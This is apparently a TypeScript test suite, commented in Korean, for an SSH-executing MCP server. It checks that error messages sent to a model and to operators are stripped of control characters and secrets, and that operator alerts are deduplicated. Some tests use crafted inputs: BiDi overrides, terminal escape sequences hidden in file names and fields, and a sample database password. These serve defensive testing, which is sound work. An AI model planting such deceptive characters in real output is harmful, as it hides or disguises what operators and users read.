    // detail 은 감사의 것이다. B-85 가 경고한 싱크가 여기로 새면 안 된다.
    const e = new SentinelError('NOT_VETTED', '맞지 않는다', { wire: "PGPASSWORD='hunter2'" })
    const m = errorToMcpResult(e)
    expect(JSON.stringify(m)).not.toContain('hunter2')
  })

  it('메시지 길이에 상한이 있다', () => {
    const m = errorToMcpResult(new SentinelError('INTERNAL', 'A'.repeat(10_000)))
    expect(m.content[0]?.text.length).toBeLessThan(1_000)
  })
})

/**
 * **라운드65 F1 — 오류 텍스트는 모델 컨텍스트로 나가는 마지막 표면이다.**
 *
 * 초판 주석은 *"`core` 의 `forMessage` 가 이미 상한을 걸지만 … 한 번 더 건다"* 라고
 * 적고 **길이만** 다시 걸었다. 그런데 이 자리에 오는 메시지가 전부 `forMessage` 를
 * 거친 것이 아니다 — **`ZodError` 는 거치지 않는다.** 그 메시지는 거부된 **키 이름**을
 * 담고 키 이름은 호출자가 고른다.
 *
 * BiDi 오버라이드 하나면 사람이 읽는 오류가 다른 것으로 보인다 — `file-inventory.ts` 의
 * `DECEPTIVE` 주석이 그 사고를 이미 적어 두었다. 정의는 하나여야 하므로 `forMessage` 를
 * 그대로 쓴다.
 */
describe('라운드65 F1 — 오류 텍스트 위생', () => {
  it('기만 코드포인트가 모델에게 그대로 가지 않는다', () => {
    const r = errorToMcpResult(
      new SentinelError('POLICY_DENIED', 'a\u202eb\u0000c\u001bd\u200be'),
    )
    const text = r.content[0]?.type === 'text' ? r.content[0].text : ''

    expect(text, 'BiDi 오버라이드가 그대로 나갔다').not.toContain('\u202e')
    expect(text, 'NUL 이 그대로 나갔다').not.toContain('\u0000')
    expect(text, 'ESC 가 그대로 나갔다').not.toContain('\u001b')
    expect(text, 'zero-width 가 그대로 나갔다').not.toContain('\u200b')
    // 코드는 여전히 기계가 읽을 수 있어야 한다.
    expect(r._meta[ERROR_CODE_META]).toBe('POLICY_DENIED')
  })

  /** 오탐 가드 — 평범한 메시지는 알아볼 수 있게 남는다. */
  it('평범한 메시지는 그대로 읽힌다', () => {
    const r = errorToMcpResult(new SentinelError('POLICY_DENIED', '허용되지 않은 명령이다'))
    const text = r.content[0]?.type === 'text' ? r.content[0].text : ''
    expect(text).toContain('허용되지 않은 명령이다')
  })
})

/**
 * **운영자 통보의 억제 (B-165 F343 · F344).** 같은 이유를 되풀이하면 stderr 를 읽지 않는 클라이언트에서 파이프가
 * 찬다. 그렇다고 **보내기 전에** 보냈다고 적으면 실패한 통보가 영영 사라진다.
 */
describe('운영자 통보는 한 번만, 보낸 뒤에 적는다 (B-165)', () => {
  const flaky = () => {
    const sent: string[] = []
    let down = true
    return {
      sent,
      sink: (m: string) => {
        if (down) {
          down = false
          throw new Error('EPIPE')
        }
        sent.push(m)
      },
    }
  }

  it('onceByReason — 실패한 통보는 다시 나가고, 성공하면 멈춘다', () => {
    const f = flaky()
    const warn = onceByReason(f.sink)
    expect(() => warn('a')).toThrow()
    warn('a')
    warn('a')
    expect(f.sent).toEqual(['a'])
  })

  /** 64자에서 자르면 "무엇을 하라" 가 잘려 나간다 — 그 문장은 우리가 쓴 고정 문장이다(B-171 F76). */
  it('우리가 쓴 오류 문장은 끝까지 나간다 — 모르는 오류는 짧게 자른다', () => {
    const long = `${'가'.repeat(200)}끝`
    const e = new SentinelError('SSH_CONNECT_FAILED', long, { why: long })
    expect(errorToMcpResult(e).content[0]?.text).toContain('가끝')
    const sent: string[] = []
    createFailureNotifier((m) => void sent.push(m))(e, 'web1')
    expect(sent.join('').split('가끝')).toHaveLength(3)
    expect(errorToMcpResult(new Error(long)).content[0]?.text).not.toContain('끝')
  })

  it('createFailureNotifier 도 같다', () => {
    const f = flaky()
    const notify = createFailureNotifier(f.sink)
    const e = new SentinelError('SSH_CONNECT_FAILED', 'x')
    expect(() => notify(e, 'web1')).toThrow()
    notify(e, 'web1')
    notify(e, 'web1')
    expect(f.sent).toHaveLength(1)
  })

  /** 지문 없이 "다르다" 만 보면 운영자가 할 수 있는 것이 없다. 값은 원격이나 라이브러리에서 온다(F160). */
  it.each(['known', 'offered', 'fingerprint', 'why'])('detail.%s 가 운영자 줄에 나가고, 제어문자는 그대로 나가지 않는다', (key) => {
    const sent: string[] = []
    const value = `앞${String.fromCharCode(27)}[2J${String.fromCharCode(10)}뒤`
    createFailureNotifier((m) => void sent.push(m))(new SentinelError('HOST_KEY_MISMATCH', 'x', { [key]: value }), 'web1')
    expect(sent).toEqual([`[HOST_KEY_MISMATCH] web1: "x" (${key}=${JSON.stringify(value)})`])
  })

  it('SFTP 를 못 쓰는 서버는 운영자에게 알린다 — 서버 설정을 고칠 사람이 그다', () => {
    const sent: string[] = []
    const notify = createFailureNotifier((m) => void sent.push(m))
    notify(new SentinelError('SFTP_UNSUPPORTED', '서버에 posix-rename 이 없다'), 'web1')
    expect(sent).toEqual([expect.stringMatching(/^\[SFTP_UNSUPPORTED\] web1: .*posix-rename/)])
  })

  it('operator 가 없는 PATH_PROTECTED 는 알리지 않는다 — 모델이 다른 이름을 고르면 된다', () => {
    const sent: string[] = []
    const notify = createFailureNotifier((m) => void sent.push(m))
    notify(new SentinelError('PATH_PROTECTED', '천장이다'), 'web1')
    notify(new SentinelError('PATH_PROTECTED', '천장이다', { stage: 'local', localLeft: '/w/a' }), 'web1')
    expect(sent).toEqual([])
  })

  /** 운영자가 하나씩 치울 이름이다. 까닭이 같다고 묶으면 둘째 파일은 설정 디렉터리에 남은 채 아무도 모른다. */
  it('남은 이름이 다르면 다른 일이다 — 같은 이름은 한 번이다', () => {
    const sent: string[] = []
    const notify = createFailureNotifier((m) => void sent.push(m))
    for (const localLeft of ['/cfg/one', '/cfg/two', '/cfg/one']) {
      notify(new SentinelError('PATH_PROTECTED', 'x', { operator: 'created-left', localLeft }), 'web1')
    }
    expect(sent.map((m) => /localLeft=(\S+)\)/.exec(m)?.[1])).toEqual(['/cfg/one', '/cfg/two'])
  })

  it('남은 이름은 길어도 끝까지 나가고, 제어문자는 그대로 나가지 않는다', () => {
    const sent: string[] = []
    const left = `/w/${'a'.repeat(1000)}${String.fromCharCode(27)}[2J/끝`
    createFailureNotifier((m) => void sent.push(m))(new SentinelError('PATH_PROTECTED', 'x', { operator: 'created-left', localLeft: left }), 'web1')
    expect(sent[0]).toContain('/끝')
    expect(sent[0]).not.toContain(String.fromCharCode(27))
  })

  it('승인을 묻지 못한 이유는 요청이 달라도 한 번만 나간다', async () => {
    const warns: string[] = []
    let call: ((a: unknown, c: unknown) => Promise<unknown>) | undefined
    registerAll(
      { registerTool: (_n: string, _c: unknown, cb: never) => (call = cb) },
      {
        tools: [execTool],
        warn: (m: string) => warns.push(m),
        deps: {},
        runPipeline: async (deps: { approver: { request: (r: unknown) => Promise<unknown> } }) => {
          await deps.approver.request({
            hostId: 'web1', sourceKind: 'exec', argvCanonical: ['id'], cwd: null, env: [], sessionOffered: true,
            wireHash: 'h', reason: 'r', recentTaints: [],
          })
          throw new Error('여기까지면 충분하다')
        },
      } as never,
    )
    const ctx = {
      mcpReq: { signal: new AbortController().signal, elicitInput: () => Promise.reject(new Error('못 묻는다')) },
    }
    for (let i = 0; i < 3; i++) await call?.({ host: 'web1', argv: ['id'] }, ctx)
    expect(warns).toEqual([expect.stringContaining('못 묻는다')])
  })
})
